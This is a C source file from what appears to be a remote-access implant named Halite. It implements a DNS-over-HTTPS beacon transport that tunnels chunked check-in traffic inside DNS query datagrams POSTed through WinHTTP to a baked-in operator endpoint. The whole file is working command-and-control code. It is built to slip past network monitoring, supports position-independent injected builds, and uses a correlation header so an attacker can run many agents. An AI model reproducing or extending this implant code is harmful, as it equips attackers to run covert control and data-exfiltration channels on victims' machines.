#include "doh.h" /* implant.h -> windows.h (winhttp.h needs it first) */
#include <winhttp.h>

#include "dns.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "profile.h"
#include "transport.h"
#include "util.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * DNS-over-HTTPS beacon transport (RFC 8484), the HTTP carrier for the
 * DNS envelope exchange (docs/protocol.md "Transports"): one check-in is
 * still one exchange of chunked tunnel queries under the baked-in zone
 * (dns.h's engine does the shaping/chunking/fallback/progress), but every
 * round is a WinHTTP POST of one DNS query datagram to the payload's
 * HALITE_DOH_URL endpoint, answered with the server's DNS reply:
 *
 *   POST <HALITE_DOH_URL>
 *   X-Halite-Exchange: <random id, the SAME on every round of one exchange>
 *   Content-Type: application/dns-message
 *   Accept: application/dns-message
 *
 *   <DNS query datagram, ID 0 (RFC 8484)>  ->  <DNS reply datagram>
 *
 * WinHTTP carries http:// and https:// alike (the URL's scheme picks
 * WINHTTP_FLAG_SECURE); winhttp.dll is resolved through the runtime api
 * table (api_names.def) so EXE and PIC builds share one code path, and
 * the PIC loader pulls the module in when the host never loaded it.
 *
 * Correlation: the UDP beacon's sessions key on (client ip, sid), but a
 * DoH endpoint sees a shared/proxied source address, so every round of
 * one exchange carries the random X-Halite-Exchange id instead — the
 * server keys the reassembly session by it (the sid label still rides
 * the query name for the profile's layout).
 *
 * Rounds are lock-step like the UDP beacon (the engine paces them),
 * DOH_SEND_RETRIES retries per round, and any ultimate failure fails the
 * exchange — the beacon loop retries the whole check-in after its 5s
 * backoff.
 */

/* One round's reply buffer: a DNS reply datagram, capped like the UDP
 * beacon's reply buffer (shaped chunks ride far below it; the cap only
 * bounds a misbehaving peer). */
#define DOH_REPLY_MAX        6144
#define DOH_SEND_RETRIES     2      /* retries after the first attempt, like DNS */
/* The X-Halite-Exchange id: 32 hex chars (128 bits) per exchange - the
 * server's correlation key must not collide across concurrent agents. */
#define DOH_EXCHANGE_ID_LEN  32
/* Per-round timeouts: resolution is a one-off (the endpoint is baked
 * in), the request rounds are LAN/CDN-scale. */
#define DOH_RESOLVE_TIMEOUT_MS 5000
#define DOH_NET_TIMEOUT_MS     10000

/* UTF-8 -> UTF-16 (xmalloc'd, NULL on failure). WinHTTP's unsuffixed
 * exports ARE the wide variants - winhttp.dll carries no A counterparts -
 * so every request string crosses over (same pattern as dotnet.c). */
static wchar_t *doh_to_wide(const char *s)
{
    int wlen = api.MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (wlen <= 0) {
        return NULL;
    }
    wchar_t *w = (wchar_t *)xmalloc((size_t)wlen * sizeof(wchar_t));
    if (!w) {
        return NULL;
    }
    if (api.MultiByteToWideChar(CP_UTF8, 0, s, -1, w, wlen) == 0) {
        xfree(w);
        return NULL;
    }
    return w;
}

/* True when every winhttp slot the transport calls is resolved. A
 * stripped host can leave them NULL; doh_post bails out with this
 * instead of calling through a NULL slot. */
static int doh_winhttp_ok(void)
{
    return api.WinHttpOpen && api.WinHttpConnect && api.WinHttpOpenRequest &&
           api.WinHttpSendRequest && api.WinHttpWriteData &&
           api.WinHttpReceiveResponse && api.WinHttpQueryDataAvailable &&
           api.WinHttpReadData && api.WinHttpQueryHeaders &&
           api.WinHttpSetTimeouts && api.WinHttpCloseHandle;
}

/* The parsed HALITE_DOH_URL in the pieces WinHTTP wants: host + port for
 * WinHttpConnect, path for WinHttpOpenRequest. */
typedef struct {
    int secure;          /* https:// */
    unsigned short port; /* explicit port, else the scheme default */
    char host[256];
    char path[2048];     /* "" when the URL carries none */
} doh_url;

/* Splits "http[s]://host[:port][/path]" into *out. 0 on success, -1 on a
 * malformed URL (a baked-in URL is operator config - fail loudly, don't
 * guess). */
static int doh_parse_url(const char *url, doh_url *out)
{
    memset(out, 0, sizeof(*out));
    const char *p = url;
    if (strncmp(p, "https://", 8) == 0) {
        out->secure = 1;
        out->port = 443;
        p += 8;
    } else if (strncmp(p, "http://", 7) == 0) {
        out->port = 80;
        p += 7;
    } else {
        return -1;
    }
    const char *host = p;
    if (*p == '[') {
        /* Bracketed IPv6 literal: colons belong to the host, not the port. */
        while (*p && *p != ']') {
            p++;
        }
        if (*p != ']') {
            return -1;
        }
        p++;
    } else {
        while (*p && *p != '/' && *p != ':') {
            p++;
        }
    }
    size_t hl = (size_t)(p - host);
    if (hl == 0 || hl > sizeof(out->host) - 1 || memchr(host, '@', hl)) {
        return -1;
    }
    memcpy(out->host, host, hl);
    out->host[hl] = '\0';
    if (*p == ':') {
        p++;
        if (*p < '0' || *p > '9') {
            return -1;
        }
        unsigned port = 0;
        while (*p >= '0' && *p <= '9') {
            port = port * 10u + (unsigned)(*p++ - '0');
            if (port > 65535u) {
                return -1;
            }
        }
        out->port = (unsigned short)port;
    }
    if (*p == '?' || *p == '#') {
        return -1; /* query / fragment: the request path owns them */
    }
    if (*p == '/') {
        size_t pl = strlen(p);
        if (pl > sizeof(out->path) - 1 || memchr(p, '?', pl) ||
            memchr(p, '#', pl)) {
            return -1;
        }
        memcpy(out->path, p, pl);
        out->path[pl] = '\0';
    }
    return 0;
}

/* ---- one query/response round (the engine's dns_query_fn) ---- */

typedef struct {
    void *connect;           /* WinHttpConnect handle (session-owned) */
    const wchar_t *path;     /* wide request path (doh_post-owned) */
    const wchar_t *verb;     /* wide "POST" (doh_post-owned) */
    const wchar_t *headers;  /* wide header block (doh_post-owned) */
    DWORD flags;             /* WINHTTP_FLAG_SECURE for https, else 0 */
    unsigned short tid;      /* 0: RFC 8484 fixes the DNS ID */
} doh_ctx;

/*
 * POSTs one query datagram and parses the reply, retrying up to
 * DOH_SEND_RETRIES times. Returns the reply's chars appended to
 * chars_out, 0 for an empty reply (ACK / end marker), -1 when the
 * retries ran out or a round failed. Unlike the UDP sender there is no
 * "keep waiting" state: each round is a discrete request/response, so a
 * failed round (transport error, non-200 status, body that does not
 * parse as a matching DNS reply) is simply re-sent.
 */
static int doh_send_query(void *vctx, const unsigned char *query,
                          size_t query_len, strbuf *chars_out)
{
    const doh_ctx *ctx = (const doh_ctx *)vctx;
    char txt[DOH_REPLY_MAX + 1];
    for (int attempt = 0; attempt <= DOH_SEND_RETRIES; attempt++) {
        unsigned char body[DOH_REPLY_MAX];
        size_t body_len = 0;
        void *req = api.WinHttpOpenRequest(ctx->connect, ctx->verb, ctx->path,
                                           NULL, NULL, NULL, ctx->flags);
        if (!req) {
            debug_log("doh: WinHttpOpenRequest failed (err=%lu)",
                      (unsigned long)api.GetLastError());
            continue;
        }
        int round_ok = 0;
        if (api.WinHttpSendRequest(req, ctx->headers, 0, NULL, 0, 0, 0)) {
            /* The body out in full (WinHttpWriteData may transfer fewer
             * bytes than requested, like a blocking send). */
            size_t sent = 0;
            int wrote_ok = 1;
            while (sent < query_len) {
                DWORD n = 0;
                if (!api.WinHttpWriteData(req, query,
                                          (DWORD)(query_len - sent), &n) ||
                    n == 0) {
                    wrote_ok = 0;
                    break;
                }
                sent += n;
            }
            if (wrote_ok && api.WinHttpReceiveResponse(req, NULL)) {
                round_ok = 1;
                /* A non-200 (proxy error, wrong endpoint) fails the
                 * round; its body would not parse as a DNS reply either.
                 * A missing status (older WinHTTP without the number
                 * flag) proceeds on the body alone. */
                DWORD status = 0;
                DWORD slen = sizeof(status);
                if (api.WinHttpQueryHeaders(
                        req,
                        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        NULL, &status, &slen, NULL) &&
                    status != 200) {
                    debug_log("doh: http status %lu", (unsigned long)status);
                    round_ok = 0;
                }
            }
        }
        if (round_ok) {
            for (;;) {
                DWORD avail = 0;
                if (!api.WinHttpQueryDataAvailable(req, &avail)) {
                    round_ok = 0;
                    break;
                }
                if (avail == 0) {
                    break; /* body complete */
                }
                DWORD take = avail;
                if (body_len + take > sizeof(body)) {
                    take = (DWORD)(sizeof(body) - body_len);
                }
                DWORD n = 0;
                if (take == 0 ||
                    !api.WinHttpReadData(req, body + body_len, take, &n) ||
                    n == 0) {
                    round_ok = 0;
                    break;
                }
                body_len += n;
            }
        }
        api.WinHttpCloseHandle(req);
        if (!round_ok) {
            debug_log("doh: request round failed (attempt %d, err=%lu)",
                      attempt + 1, (unsigned long)api.GetLastError());
            continue; /* retry the whole round */
        }
        debug_log("doh: reply received (%lu bytes)", (unsigned long)body_len);
        int got = dns_parse_reply(body, body_len, ctx->tid, txt,
                                  sizeof(txt));
        if (got < 0) {
            debug_log("doh: reply did not parse (tid mismatch or bad format)"
                      " - retrying");
            continue;
        }
        if (got == 0) {
            debug_log("doh: reply parsed: empty (ACK / end marker)");
            return 0; /* empty reply: ACK (request) / end (fetch) */
        }
        debug_log("doh: reply parsed: %d chars", got);
        if (sb_append(chars_out, txt, (size_t)got) != 0) {
            debug_log("doh: out of memory appending reply");
            return -1;
        }
        return got;
    }
    debug_log("doh: retries exhausted (%d attempts)", DOH_SEND_RETRIES + 1);
    return -1;
}

/* ---- transport ---- */

static int doh_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    if (!doh_winhttp_ok()) {
        debug_log("doh: winhttp slots unresolved");
        return -1;
    }
    /* The agent key rides inside the body as a WIRE_CI_KEY TLV (the DoH
     * request shape is the DNS envelope's, not the HTTP transport's);
     * agent_key is HTTP-only. */
    (void)agent_key;
    if (cfg->doh_url[0] == '\0') {
        debug_log("doh: payload built without a DoH URL");
        return -1;
    }

    doh_url url;
    if (doh_parse_url(cfg->doh_url, &url) != 0) {
        debug_log("doh: malformed HALITE_DOH_URL (%s)", cfg->doh_url);
        return -1;
    }

    /* One random exchange id per exchange: it rides X-Halite-Exchange on
     * EVERY request of this exchange - the server's correlation key for
     * the chunked rounds. */
    char exchange_id[DOH_EXCHANGE_ID_LEN + 1];
    for (int i = 0; i < DOH_EXCHANGE_ID_LEN; i++) {
        exchange_id[i] = "0123456789abcdef"[rand() & 0xF];
    }
    exchange_id[DOH_EXCHANGE_ID_LEN] = '\0';

    /* The request header block: the exchange id + the RFC 8484 content
     * type (raw DNS wire format in both directions). */
    char hdrs[160];
    snprintf(hdrs, sizeof(hdrs),
             "X-Halite-Exchange: %s\r\n"
             "Content-Type: application/dns-message\r\n"
             "Accept: application/dns-message\r\n",
             exchange_id);

    wchar_t *w_host = doh_to_wide(url.host);
    wchar_t *w_path = doh_to_wide(url.path[0] ? url.path : "/dns-query");
    wchar_t *w_hdrs = doh_to_wide(hdrs);
    wchar_t *w_verb = doh_to_wide("POST");
    wchar_t *w_ua = HALITE_PROFILE_USER_AGENT[0]
                        ? doh_to_wide(HALITE_PROFILE_USER_AGENT)
                        : NULL;
    int rc = -1;
    if (!w_host || !w_path || !w_hdrs || !w_verb ||
        (HALITE_PROFILE_USER_AGENT[0] && !w_ua)) {
        debug_log("doh: out of memory widening request strings");
    } else {
        void *session =
            api.WinHttpOpen(w_ua, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL,
                            NULL, 0);
        if (!session) {
            debug_log("doh: WinHttpOpen failed (err=%lu)",
                      (unsigned long)api.GetLastError());
        } else {
            api.WinHttpSetTimeouts(session, DOH_RESOLVE_TIMEOUT_MS,
                                   DOH_NET_TIMEOUT_MS, DOH_NET_TIMEOUT_MS,
                                   DOH_NET_TIMEOUT_MS);
            void *connect = api.WinHttpConnect(session, w_host, url.port, 0);
            if (!connect) {
                debug_log("doh: WinHttpConnect failed (err=%lu)",
                          (unsigned long)api.GetLastError());
            } else {
                doh_ctx ctx;
                ctx.connect = connect;
                ctx.path = w_path;
                ctx.verb = w_verb;
                ctx.headers = w_hdrs;
                ctx.flags = url.secure ? WINHTTP_FLAG_SECURE : 0;
                ctx.tid = 0; /* RFC 8484: the DNS ID is always 0 */
                dns_io io = {
                    .tag        = "doh",
                    .dest       = cfg->doh_url,
                    .send_query = doh_send_query,
                    /* Discrete request/response rounds: nothing can be
                     * "in flight" behind a reassembly mismatch. */
                    .drain      = NULL,
                    .ctx        = &ctx,
                };
                rc = dns_exchange(cfg, ctx.tid, &io, body, body_len, resp);
                api.WinHttpCloseHandle(connect);
            }
            api.WinHttpCloseHandle(session);
        }
    }
    xfree(w_host);
    xfree(w_path);
    xfree(w_hdrs);
    xfree(w_verb);
    xfree(w_ua);
    return rc;
}

static void doh_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* The DoH request cap: same DNS envelope, same 8192-byte clip - the
 * beacon loop truncates queued results to fit one exchange (the DoH
 * request limit IS the DNS request limit). */
static size_t doh_request_limit(void)
{
    return DNS_MAX_REQUEST;
}

const implant_transport transport_doh = {
    .name            = "doh",
    .init            = net_wsa_init,
    .post            = doh_post,
    .free_response   = doh_free_response,
    .request_limit   = doh_request_limit,
};
